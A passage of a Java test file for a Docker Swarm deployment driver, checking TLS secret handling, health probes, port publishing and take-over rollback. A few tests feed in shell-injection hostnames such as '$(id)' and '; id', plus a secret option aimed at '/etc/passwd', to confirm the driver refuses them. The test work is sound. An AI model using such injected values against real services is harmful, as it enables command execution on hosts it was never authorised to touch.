          tlsGateway(List.of(CERTIFICATE), List.of("gateway.qits.wohlben.eu"));

      List<String> create = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));
      assertEquals(List.of(PLAIN_CURL), after(create, "--health-cmd"), off + ": " + create);
      List<String> update = driver.buildUpdateArgv(spec, "dev-qits-gateway");
      assertEquals(List.of(PLAIN_CURL), after(update, "--health-cmd"), off + ": " + update);
    }
    // Any other value leaves TLS on, and the probe with it.
    SwarmDeploymentDriver on =
        driver(
            Map.of(DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.env.QITS_INGRESS_TLS_ENABLED", "true"));
    DeploymentDriver.ServiceSpec spec =
        tlsGateway(List.of(CERTIFICATE), List.of("gateway.qits.wohlben.eu"));
    List<String> create = on.buildCreateArgv(spec, "dev-qits-gateway", on.collapse(spec));
    assertEquals(List.of(TWO_CURLS), after(create, "--health-cmd"), create.toString());
  }

  @Test
  void aServedHostThatCouldCarryAShellCommandIsRefusedBeforeTheProbeIsBuilt() {
    // The host lands inside a string a shell in the container runs: an allowlist, no exceptions.
    SwarmDeploymentDriver driver = driver();
    for (String hostile :
        List.of("gateway.qits.wohlben.eu; id", "gate way.qits.wohlben.eu", "$(id).qits.wohlben.eu")) {
      DeploymentDriver.ServiceSpec spec = tlsGateway(List.of(CERTIFICATE), List.of(hostile));
      assertThrows(
          IllegalArgumentException.class,
          () -> driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec)),
          hostile);
      assertThrows(
          IllegalArgumentException.class,
          () -> driver.buildUpdateArgv(spec, "dev-qits-gateway"),
          hostile);
    }
  }

  @Test
  void aMemoryServiceIsLabelledSoAndStillHandedTheCertificate() {
    // qits-3258: the label tells the rollout to leave it alone; it still boots from the secrets.
    SwarmDeploymentDriver driver = driver();
    AccessShape tls = new AccessShape(AccessShape.Ingress.UNSET, true, false, false, null);
    DeploymentDriver.ServiceSpec memory =
        spec(DeploymentDriver.UpdateOrder.START_FIRST, List.of(CERTIFICATE))
            .withAccess(tls.withCertificateReload(AccessShape.CertificateReload.MEMORY));

    List<String> argv = driver.buildCreateArgv(memory, "dev-qits-gateway", driver.collapse(memory));

    assertTrue(
        after(argv, "--label").contains("qits.platform.deployments.certificate-reload=memory"),
        argv.toString());
    assertEquals(2, afterEach(argv, "--secret").size(), argv.toString());
    assertFalse(
        SwarmDeploymentDriver.absentLabels(memory).contains(DeploymentDriver.CERTIFICATE_RELOAD_LABEL));
    assertFalse(
        SwarmDeploymentDriver.absentLabels(
                memory.withAccess(tls.withCertificateReload(AccessShape.CertificateReload.RESTART)))
            .contains(DeploymentDriver.CERTIFICATE_RELOAD_LABEL));
  }

  @Test
  void aServiceThatNoLongerStatesTheKeyLosesTheReloadLabel() {
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec unset =
        spec(DeploymentDriver.UpdateOrder.START_FIRST, List.of(CERTIFICATE))
            .withAccess(new AccessShape(AccessShape.Ingress.UNSET, true, false, false, null));

    List<String> argv = driver.buildCreateArgv(unset, "dev-qits-gateway", driver.collapse(unset));

    assertTrue(
        after(argv, "--label").stream().noneMatch(l -> l.startsWith(DeploymentDriver.CERTIFICATE_RELOAD_LABEL)),
        argv.toString());
    assertTrue(
        SwarmDeploymentDriver.absentLabels(unset).contains(DeploymentDriver.CERTIFICATE_RELOAD_LABEL));
  }

  /** No env entry of the argv holds key material, by name or by content. */
  private static void assertNoKeyMaterialInTheEnv(List<String> argv) {
    for (String flag : List.of("--env", "--env-add")) {
      for (String entry : afterEach(argv, flag)) {
        assertFalse(entry.contains("PRIVATE KEY"), entry);
        assertFalse(entry.contains("CERTIFICATE_KEY"), entry);
        assertFalse(entry.contains("CERTIFICATE_PEM"), entry);
        assertFalse(entry.contains(PRIVATE_KEY_PEM), entry);
        assertFalse(entry.contains("=KEY"), entry);
      }
    }
    assertTrue(argv.stream().noneMatch(token -> token.contains(PRIVATE_KEY_PEM)), argv.toString());
  }

  /** Every value that follows {@code flag} in {@code argv}. */
  private static List<String> afterEach(List<String> argv, String flag) {
    List<String> values = new ArrayList<>();
    for (int i = 0; i + 1 < argv.size(); i++) {
      if (flag.equals(argv.get(i))) {
        values.add(argv.get(i + 1));
      }
    }
    return values;
  }

  private static final String PRIVATE_KEY_PEM =
      "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASC\n-----END PRIVATE KEY-----\n";

  private DeploymentDriver.ServiceSpec tlsWithCertificate(String serial) {
    return spec(
            DeploymentDriver.UpdateOrder.START_FIRST,
            List.of(
                DeploymentDriver.ResourceBinding.certificate(
                    "-----BEGIN CERTIFICATE-----\nchain\n-----END CERTIFICATE-----\n",
                    PRIVATE_KEY_PEM,
                    serial)))
        .withAccess(new AccessShape(AccessShape.Ingress.UNSET, true, false, false, null));
  }

  @Test
  void aTlsServiceSpecHoldsNoKeyMaterialInItsEnv() {
    // The coordinator's review: an env entry is part of the swarm service spec, which every swarm
    // read API and `docker service inspect` show.
    SwarmDeploymentDriver driver = driver();
    DeploymentDriver.ServiceSpec spec = tlsWithCertificate("4a1f");

    List<String> argv = driver.buildCreateArgv(spec, "dev-qits-gateway", driver.collapse(spec));

    assertNoKeyMaterialInTheEnv(argv);
    assertEquals(2, afterEach(argv, "--secret").size(), argv.toString());
  }

  @Test
  void applyCreatesTheSecretsFromStdinAndPrunesOlderSerials() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("secret inspect --format {{.ID}} qits-tls-4a1f", result(1, "no such secret"));
    cli.script("secret create", result(0, "secretid\n"));
    cli.script(
        "secret ls --filter",
        result(0, "qits-tls-4a1f-crt\nqits-tls-4a1f-key\nqits-tls-3b-crt\nqits-tls-3b-key\nother\n"));
    cli.script("secret rm qits-tls-3b-key", result(1, "in use"));

    DeploymentDriver.ApplyResult applied = driver.apply(tlsWithCertificate("4A:1F"));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    List<String> create = cli.matching("secret create");
    assertEquals(
        List.of(
            "docker", "secret", "create", "--label",
            "qits.platform.deployments.certificate-serial=4A:1F", "qits-tls-4a1f-crt", "-"),
        create);
    assertTrue(cli.inputs.contains(PRIVATE_KEY_PEM), "the key travels on stdin");
    for (List<String> call : cli.calls) {
      assertFalse(String.join(" ", call).contains("PRIVATE KEY"), call.toString());
    }
    List<String> serviceCreate = cli.matching("service create");
    assertFalse(serviceCreate.isEmpty(), cli.calls.toString());
    assertNoKeyMaterialInTheEnv(serviceCreate);
    assertEquals(2, afterEach(serviceCreate, "--secret").size(), serviceCreate.toString());
    assertEquals(1, cli.count("secret rm qits-tls-3b-crt"));
    assertEquals(0, cli.count("secret rm qits-tls-4a1f"), "the current serial stays");
    assertEquals(0, cli.count("secret rm other"), "a secret of another kind is never touched");
  }

  @Test
  void aSecretThatCannotBeMadeRefusesTheDeployment() {
    // qits-3261: no volume to fall back on; nothing is created or updated.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("secret inspect", result(1, "no such secret"));
    cli.script("secret create", result(1, "permission denied"));

    DeploymentDriver.ApplyResult applied = driver.apply(tlsWithCertificate("4a1f"));

    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertTrue(applied.detail().contains("certificate unavailable"), applied.detail());
    assertTrue(applied.detail().contains("permission denied"), applied.detail());
    assertTrue(cli.matching("service create").isEmpty(), cli.calls.toString());
    assertTrue(cli.matching("service update").isEmpty(), cli.calls.toString());
  }

  @Test
  void aHeldCertificateIsHandedAgainFromItsSecrets() {
    // qits-3261 case a: qits-certificates, deployed while it cannot answer, keeps the serial it
    // holds. The secrets exist; nothing is created and nothing is swapped.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("secret inspect --format {{.ID}} qits-tls-4a1f", result(0, "id\n"));
    cli.script(
        SwarmDeploymentDriver.SPEC_SECRETS_FORMAT,
        result(0, "qits-tls-4a1f-crt|qits-tls.crt\nqits-tls-4a1f-key|qits-tls.key\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(held("4a1f"));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome(), applied.detail());
    assertEquals(0, cli.count("secret create"), cli.calls.toString());
    List<String> update = cli.matching("service update");
    assertTrue(afterEach(update, "--secret-rm").isEmpty(), update.toString());
    assertTrue(afterEach(update, "--secret-add").isEmpty(), update.toString());
    assertTrue(
        after(update, "--env-add")
            .containsAll(
                List.of(
                    "QITS_TLS_CERT_FILE=/run/secrets/qits-tls.crt",
                    "QITS_RESOURCE_CERTIFICATE_SERIAL=4a1f")),
        update.toString());
    assertTrue(
        after(update, "--label-add").contains("qits.platform.deployments.certificate-serial=4a1f"),
        update.toString());
  }

  @Test
  void aHeldCertificateWhoseSecretsAreGoneIsDeployedWithoutOne() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("secret inspect", result(1, "no such secret"));

    DeploymentDriver.ApplyResult applied = driver.apply(held("4a1f"));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome(), applied.detail());
    assertEquals(0, cli.count("secret create"), cli.calls.toString());
    List<String> create = cli.matching("service create");
    assertTrue(afterEach(create, "--secret").isEmpty(), create.toString());
    assertTrue(create.stream().noneMatch(token -> token.startsWith("QITS_TLS_")), create.toString());
  }

  private DeploymentDriver.ServiceSpec held(String serial) {
    return spec(
            DeploymentDriver.UpdateOrder.STOP_FIRST,
            List.of(DeploymentDriver.ResourceBinding.heldCertificate(serial)))
        .withAccess(new AccessShape(AccessShape.Ingress.UNSET, true, false, false, null));
  }

  @Test
  void anUpdateSwapsTheSecretsOfAnOlderSerial() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("secret inspect --format {{.ID}} qits-tls-", result(0, "id\n"));
    cli.script(
        SwarmDeploymentDriver.SPEC_SECRETS_FORMAT,
        result(0, "qits-tls-3b-crt|qits-tls.crt\nqits-tls-3b-key|qits-tls.key\napp-own|own\n"));
    cli.script(
        "ContainerSpec.Env",
        result(0, "QITS_RESOURCE_CERTIFICATE_KEY=old\nQITS_RESOURCE_CERTIFICATE_PEM=old\n"));

    driver.apply(tlsWithCertificate("4a1f"));

    List<String> update = cli.matching("service update");
    assertFalse(update.isEmpty(), cli.calls.toString());
    assertEquals(
        List.of("qits-tls-3b-crt", "qits-tls-3b-key"), afterEach(update, "--secret-rm"), update.toString());
    assertEquals(
        List.of(
            "source=qits-tls-4a1f-crt,target=qits-tls.crt,uid=0,gid=0,mode=0440",
            "source=qits-tls-4a1f-key,target=qits-tls.key,uid=0,gid=0,mode=0440"),
        afterEach(update, "--secret-add"),
        update.toString());
    assertTrue(
        after(update, "--env-rm")
            .containsAll(List.of("QITS_RESOURCE_CERTIFICATE_KEY", "QITS_RESOURCE_CERTIFICATE_PEM")),
        update.toString());
    assertNoKeyMaterialInTheEnv(update);
  }

  /** One update of a `tls: wildcard` service whose live spec has no secrets yet: its argv. */
  private List<String> firstTlsUpdate(boolean self) {
    SwarmDeploymentDriver driver = driver();
    if (self) {
      driver.hostnameFile = hostnameFile("this-task-container");
      cli.script("Config.Labels", result(0, "dev-qits-gateway"));
    }
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("secret inspect --format {{.ID}} qits-tls-", result(0, "id\n"));
    cli.script(SwarmDeploymentDriver.SPEC_SECRETS_FORMAT, result(0, ""));

    DeploymentDriver.ApplyResult applied = driver.apply(tlsWithCertificate("4a1f"));

    assertEquals(
        self ? DeploymentDriver.ApplyOutcome.HANDED_OFF : DeploymentDriver.ApplyOutcome.APPLIED,
        applied.outcome(),
        applied.detail());
    List<String> update = cli.matching("service update");
    assertFalse(update.isEmpty(), cli.calls.toString());
    return update;
  }

  @Test
  void theDeployersOwnUpdateCarriesTheCertificateSecretsLikeEveryOther() {
    // qits-3485, live on 2026-12-08: the deployer's self-update pointed QITS_TLS_CERT_FILE at
    // /run/secrets and attached no secret, so 2026.1208.35950 could not start and swarm rolled it
    // back. The self-update and the ordinary update now state the same certificate.
    List<String> normal = firstTlsUpdate(false);
    List<String> self = firstTlsUpdate(true);

    List<String> secrets =
        List.of(
            "source=qits-tls-4a1f-crt,target=qits-tls.crt,uid=0,gid=0,mode=0440",
            "source=qits-tls-4a1f-key,target=qits-tls.key,uid=0,gid=0,mode=0440");
    assertEquals(secrets, afterEach(normal, "--secret-add"), normal.toString());
    assertEquals(secrets, afterEach(self, "--secret-add"), self.toString());
    List<String> tlsEnv =
        List.of(
            "QITS_TLS_CERT_FILE=/run/secrets/qits-tls.crt",
            "QITS_TLS_KEY_FILE=/run/secrets/qits-tls.key");
    assertTrue(afterEach(normal, "--env-add").containsAll(tlsEnv), normal.toString());
    assertTrue(afterEach(self, "--env-add").containsAll(tlsEnv), self.toString());
    assertNoKeyMaterialInTheEnv(self);
  }

  @Test
  void droppingTlsRemovesTheCertificateSecrets() {
    assertEquals(
        new SwarmDeploymentDriver.SecretDelta(List.of("qits-tls-3b-crt", "qits-tls-3b-key"), List.of()),
        SwarmDeploymentDriver.secretDelta(
            List.of("qits-tls-3b-crt|qits-tls.crt", "qits-tls-3b-key|qits-tls.key", "app-own|own"),
            List.of()));
  }

  @Test
  void aBindingNeverPrintsItsSecretValues() {
    String printed = tlsWithCertificate("4a1f").resources().toString();
    assertFalse(printed.contains("PRIVATE KEY"), printed);
    assertTrue(printed.contains("4a1f"), printed);
    assertFalse(
        DeploymentDriver.ResourceBinding.postgres("db", "jdbc:x", "u", "hunter2").toString().contains("hunter2"));
  }

  @Test
  void aBadSecretOptionIsRefused() {
    SwarmDeploymentDriver driver = driver();
    driver.tlsSecretOptions = "uid=0,target=/etc/passwd";
    assertThrows(IllegalArgumentException.class, driver::secretOptions);
  }

  @Test
  void anUpdateWithoutAFetchedCertificateKeepsTheSerialLabel() {
    DeploymentDriver.ServiceSpec without =
        spec().withAccess(new AccessShape(AccessShape.Ingress.UNSET, true, false, false, null));
    List<String> absent = SwarmDeploymentDriver.absentLabels(without);
    assertFalse(absent.contains(DeploymentDriver.CERTIFICATE_SERIAL_LABEL), absent.toString());
    assertTrue(absent.contains(DeploymentDriver.CERTIFICATE_RELOAD_LABEL), absent.toString());
    assertTrue(
        SwarmDeploymentDriver.absentLabels(spec()).contains(DeploymentDriver.CERTIFICATE_SERIAL_LABEL),
        "without `tls: wildcard` the serial label goes");
  }

  // --- held ports: the way back of a take-over (qits-3259) ----------------------------------------

  // --- publish flags against what docker 29 does (2026-12-07 gateway cutover) ---------------------

  @Test
  void aPortIsRemovedInTheLongFormWithItsOwnMode() {
    // Proved by hand on docker 29.7.2: `--publish-rm 47999:47999/udp` and `--publish-rm 47999/udp`
    // answer 0 and leave a host-mode port; `mode=host,published=…,target=…,protocol=udp` removes
    // it. The short form removes an ingress port, so ingress is spelled out too.
    assertEquals(
        "mode=host,published=47812,target=47812,protocol=udp",
        SwarmDeploymentDriver.publishRmSpelling("47812:47812/udp host"));
    assertEquals(
        "mode=ingress,published=8081,target=8080,protocol=tcp",
        SwarmDeploymentDriver.publishRmSpelling("8081:8080/tcp ingress"));
    assertEquals(
        "mode=host,published=8443,target=443,protocol=tcp",
        SwarmDeploymentDriver.publishRmSpelling("8443:443/tcp host\n"));
    assertEquals(
        "mode=ingress,published=53,target=53,protocol=udp",
        SwarmDeploymentDriver.publishRmSpelling("53:53/udp"),
        "a line with no mode is docker's default, ingress");
    assertEquals("47812/udp", SwarmDeploymentDriver.portKeyOfLive("47812:47812/udp host"));
    assertEquals("8081/tcp", SwarmDeploymentDriver.portKeyOfLive("8081:8080/tcp"));
  }

  @Test
  void removalsAndAdditionsSpellEveryModeAndProtocolInTheExactArgv() {
    List<String> base = List.of("docker", "service", "update", "--detach", "--image", "x", "svc");
    List<String> removed =
        SwarmDeploymentDriver.withPublishRemovals(
            base, List.of("47812:47812/udp host", "8081:8080/tcp ingress"));
    assertEquals(
        List.of(
            "docker", "service", "update", "--detach",
            "--publish-rm", "mode=host,published=47812,target=47812,protocol=udp",
            "--publish-rm", "mode=ingress,published=8081,target=8080,protocol=tcp",
            "--image", "x", "svc"),
        removed);
    List<String> added =
        SwarmDeploymentDriver.withPublishAdditions(
            base,
            List.of(
                new ServiceExtras.Publish(null, 47812, 47812, "udp"),
                new ServiceExtras.Publish(null, 8081, 8080, null)),
            DeploymentDriver.PublishMode.HOST);
    assertEquals(
        List.of(
            "docker", "service", "update", "--detach",
            "--publish-add", "published=47812,target=47812,protocol=udp,mode=host",
            "--publish-add", "published=8081,target=8080,protocol=tcp,mode=host",
            "--image", "x", "svc"),
        added);
    List<String> ingress =
        SwarmDeploymentDriver.withPublishAdditions(
            base,
            List.of(new ServiceExtras.Publish(null, 53, 53, "udp")),
            DeploymentDriver.PublishMode.INGRESS);
    assertEquals("published=53,target=53,protocol=udp,mode=ingress", ingress.get(5));
  }

  @Test
  void aYieldThatLeavesThePortRefusesAtOnceAndRollsTheYielderBack() {
    // The 2026-12-07 cutover: the yield answered 0, the port stayed, the edge's start-first task
    // sat Pending and the gateway was created after a 300 s wait. Now the spec is read back.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} dev-qits-edge-private", result(0, "edge123"));
    cli.script(
        SwarmDeploymentDriver.SPEC_PORTS_FORMAT + " dev-qits-edge-private",
        result(0, "47812:47812/udp host\n"),
        result(0, "47812:47812/udp host\n"));
    cli.script("service.name=dev-qits-edge-private", result(0, "c1\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(taker());

    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertTrue(applied.detail().contains("still publishes [47812:47812/udp host]"), applied.detail());
    assertTrue(applied.detail().contains("dev-qits-edge-private rolled back"), applied.detail());
    assertEquals(0, cli.count("service create"), "the taker is not created");
    assertEquals(1, cli.count("service rollback --detach dev-qits-edge-private"));
    assertEquals(1, cli.count("service.name=dev-qits-edge-private"), "no wait for the old task");
    assertEquals(java.util.Optional.empty(), driver.undoTakeOver(taker()), "nothing on record");
  }

  @Test
  void aYieldTheRuntimeRefusesLeavesTheYielderAlone() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} dev-qits-edge-private", result(0, "edge123"));
    cli.script(
        SwarmDeploymentDriver.SPEC_PORTS_FORMAT + " dev-qits-edge-private",
        result(0, "47812:47812/udp host\n"));
    cli.script("service.name=dev-qits-edge-private", result(0, "c1\n"));
    cli.script("--publish-rm", result(1, "update out of sequence"));

    DeploymentDriver.ApplyResult applied = driver.apply(taker());

    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertTrue(applied.detail().contains("could not give up"), applied.detail());
    assertEquals(0, cli.count("service create"));
    assertEquals(0, cli.count("service rollback"), "its spec never changed");
  }

  @Test
  void anOldTaskThatOutlivesTheDeadlineRefusesAndRollsTheYielderBack() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} dev-qits-edge-private", result(0, "edge123"));
    cli.script(
        SwarmDeploymentDriver.SPEC_PORTS_FORMAT + " dev-qits-edge-private",
        result(0, "47812:47812/udp host\n"),
        result(0, ""));
    cli.script("service.name=dev-qits-edge-private", result(0, "c1\n"));
    virtualTime(driver);

    DeploymentDriver.ApplyResult applied = driver.apply(taker());

    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertTrue(applied.detail().contains("old task still runs after 300s"), applied.detail());
    assertEquals(0, cli.count("service create"));
    assertEquals(1, cli.count("service rollback --detach dev-qits-edge-private"));
  }

  @Test
  void undoingACreatedTakerRemovesItBeforeTheYielderRollsBack() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} dev-qits-edge-private", result(0, "edge123"));
    cli.script(
        SwarmDeploymentDriver.SPEC_PORTS_FORMAT + " dev-qits-edge-private",
        result(0, "47812:47812/udp host\n"),
        result(0, ""));
    cli.script("service.name=dev-qits-edge-private", result(0, "c1\n"), result(0, ""));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, driver.apply(taker()).outcome());

    DeploymentDriver.TakeOverUndo undo = driver.undoTakeOver(taker()).orElseThrow();

    List<String> joined = cli.calls.stream().map(argv -> String.join(" ", argv)).toList();
    int removed = indexOf(joined, "service rm dev-qits-gateway");
    int rolled = indexOf(joined, "service rollback --detach dev-qits-edge-private");
    assertTrue(removed >= 0 && rolled > removed, joined.toString());
    assertEquals(Set.of("47812/udp"), undo.ports());
    assertTrue(undo.sentence().contains("dev-qits-gateway removed"), undo.sentence());
    assertEquals(java.util.Optional.empty(), driver.undoTakeOver(taker()), "undone once");
  }

  @Test
  void undoingAnUpdatedTakerRemovesTheTakenPortInTheLongForm() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "gw123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} dev-qits-edge-private", result(0, "edge123"));
    cli.script(
        SwarmDeploymentDriver.SPEC_PORTS_FORMAT + " dev-qits-edge-private",
        result(0, "47812:47812/udp host\n"),
        result(0, ""));
    cli.script(
        SwarmDeploymentDriver.SPEC_PORTS_FORMAT + " dev-qits-gateway",
        result(0, ""),
        result(0, "47812:47812/udp host\n8081:8080/tcp ingress\n"));
    cli.script("service.name=dev-qits-edge-private", result(0, "c1\n"), result(0, ""));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, driver.apply(taker()).outcome());

    driver.undoTakeOver(taker()).orElseThrow();

    List<String> released =
        cli.calls.stream()
            .filter(argv -> argv.contains("--publish-rm") && argv.getLast().equals("dev-qits-gateway"))
            .findFirst()
            .orElse(List.of());
    assertEquals(
        List.of(
            "docker", "service", "update", "--detach",
            "--publish-rm", "mode=host,published=47812,target=47812,protocol=udp",
            "dev-qits-gateway"),
        released,
        "only the taken port, never 8081");
    assertEquals(1, cli.count("service rollback --detach dev-qits-edge-private"));
    assertEquals(0, cli.count("service rm"));
  }

  @Test
  void aTakeOverThatWentLiveIsNeverUndone() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script("--format {{.ID}} dev-qits-edge-private", result(0, "edge123"));
    cli.script(
        SwarmDeploymentDriver.SPEC_PORTS_FORMAT + " dev-qits-edge-private",
        result(0, "47812:47812/udp host\n"),
        result(0, ""));
    cli.script("service.name=dev-qits-edge-private", result(0, "c1\n"), result(0, ""));
    driver.apply(taker());

    driver.tookOverSettled(taker());

    assertEquals(java.util.Optional.empty(), driver.undoTakeOver(taker()));
    assertEquals(0, cli.count("service rollback"));
  }
  @Test
  void anUndeclaredPortGoesAndADeclaredOneLackingComes() {
    ServiceExtras.Publish declared = new ServiceExtras.Publish(null, 47812, 47812, "udp");
    DeploymentDriver.PublishMode host = DeploymentDriver.PublishMode.HOST;
    SwarmDeploymentDriver.PublishDelta standby =
        SwarmDeploymentDriver.publishDelta(
            List.of("47812:47812/udp host", "8080:8080/tcp ingress"), List.of(), host);
    assertEquals(List.of("47812:47812/udp host", "8080:8080/tcp ingress"), standby.removals());
    assertEquals(List.of(), standby.additions());

    SwarmDeploymentDriver.PublishDelta owner =
        SwarmDeploymentDriver.publishDelta(List.of(), List.of(declared), host);
    assertEquals(List.of(), owner.removals());
    assertEquals(List.of(declared), owner.additions());

    SwarmDeploymentDriver.PublishDelta live =
        SwarmDeploymentDriver.publishDelta(List.of("47812:47812/udp host"), List.of(declared), host);
    assertEquals(new SwarmDeploymentDriver.PublishDelta(List.of(), List.of()), live);

    // A changed mode or target is a removal and an addition.
    SwarmDeploymentDriver.PublishDelta moved =
        SwarmDeploymentDriver.publishDelta(
            List.of("47812:47812/udp ingress", "8081:8080/tcp host"),
            List.of(declared, new ServiceExtras.Publish(null, 8081, 9090, null)),
            host);
    assertEquals(List.of("47812:47812/udp ingress", "8081:8080/tcp host"), moved.removals());
    assertEquals(2, moved.additions().size());
  }

  @Test
  void anUpdateRemovesAnUndeclaredHostPortAndMountWithoutHeldPorts() {
    // 2026-12-07: the gateway's standby version kept 47812/udp (host) and the edge's wireguard
    // mount, because no ownership row said it held them, and its task sat Pending on the port.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(SwarmDeploymentDriver.SPEC_PORTS_FORMAT, result(0, "47812:47812/udp host\n"));
    cli.script(
        SwarmDeploymentDriver.SPEC_MOUNTS_FORMAT,
        result(0, "qits-edge-private-wireguard|/import/edge-wireguard\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    assertEquals(0, cli.count("service rm"), "a rolling update, never a recreate");
    List<String> update = cli.matching("service update");
    assertEquals(
        List.of("mode=host,published=47812,target=47812,protocol=udp"),
        after(update, "--publish-rm"),
        update.toString());
    assertEquals(List.of("/import/edge-wireguard"), after(update, "--mount-rm"), update.toString());
  }

  @Test
  void anUpdateKeepsEveryDeclaredPortAndMount() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(SwarmDeploymentDriver.SPEC_PORTS_FORMAT, result(0, "47812:47812/udp host\n"));
    cli.script(
        SwarmDeploymentDriver.SPEC_MOUNTS_FORMAT,
        result(0, "qits-edge-private-wireguard|/import/edge-wireguard\n"));
    DeploymentDriver.ServiceSpec declares =
        spec(
                List.of(
                    new DeploymentDriver.VolumeMount(
                        "qits-edge-private-wireguard", "/import/edge-wireguard", false)))
            .withShape(
                new DeclaredShape(
                    List.of(), List.of("47812:47812/udp"), List.of(), List.of(), List.of(), 1, null));

    driver.apply(declares);

    List<String> update = cli.matching("service update");
    assertFalse(update.contains("--publish-rm"), update.toString());
    assertFalse(update.contains("--publish-add"), update.toString());
    assertFalse(update.contains("--mount-rm"), update.toString());
  }

  @Test
  void onlySharedVolumesTheApplicationDoesNotOwnAreRemovedWhenUndeclared() {
    List<String> live =
        List.of(
            "qits-edge-private-wireguard|/import/edge-wireguard",
            "qits-gateway-data|/data",
            "/var/run/docker.sock|/var/run/docker.sock",
            "qits_shared_m2|/m2",
            "qits-edge-letsencrypt|/import/le");
    assertEquals(
        List.of("/import/edge-wireguard", "/import/le"),
        SwarmDeploymentDriver.undeclaredSharedMounts(live, Set.of("/m2"), "qits-gateway"),
        "own data, a bind and a declared target stay");
    assertEquals(
        List.of(),
        SwarmDeploymentDriver.undeclaredSharedMounts(live, Set.of("/m2"), "qits-edge-private"),
        "the owner's own volumes are never touched");
  }

  @Test
  void aPortThatCannotBeReadIsLeftAlone() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(SwarmDeploymentDriver.SPEC_PORTS_FORMAT, result(0, "svc123\n"), result(1, "busy"));

    driver.apply(
        spec()
            .withShape(
                new DeclaredShape(
                    List.of(), List.of("47812:47812/udp"), List.of(), List.of(), List.of(), 1, null)));

    List<String> update = cli.matching("service update");
    assertFalse(update.contains("--publish-rm") || update.contains("--publish-add"), update.toString());

    cli.calls.clear();
    driver.apply(
        spec()
            .withShape(
                new DeclaredShape(
                    List.of(), List.of("47812:47812/udp"), List.of(), List.of(), List.of(), 1, null)));
    List<String> failed = cli.matching("service update");
    assertFalse(failed.contains("--publish-rm") || failed.contains("--publish-add"), failed.toString());
  }

  @Test
  void anUpdateOfATakerAtStandbyRemovesTheHeldPort() {
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(SwarmDeploymentDriver.SPEC_PORTS_FORMAT, result(0, "47812:47812/udp host\n"));

    DeploymentDriver.ApplyResult applied =
        driver.apply(spec().withAccess(AccessShape.NONE.withHeldPorts(Set.of("47812/udp"))));

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome());
    List<String> update = cli.matching("service update");
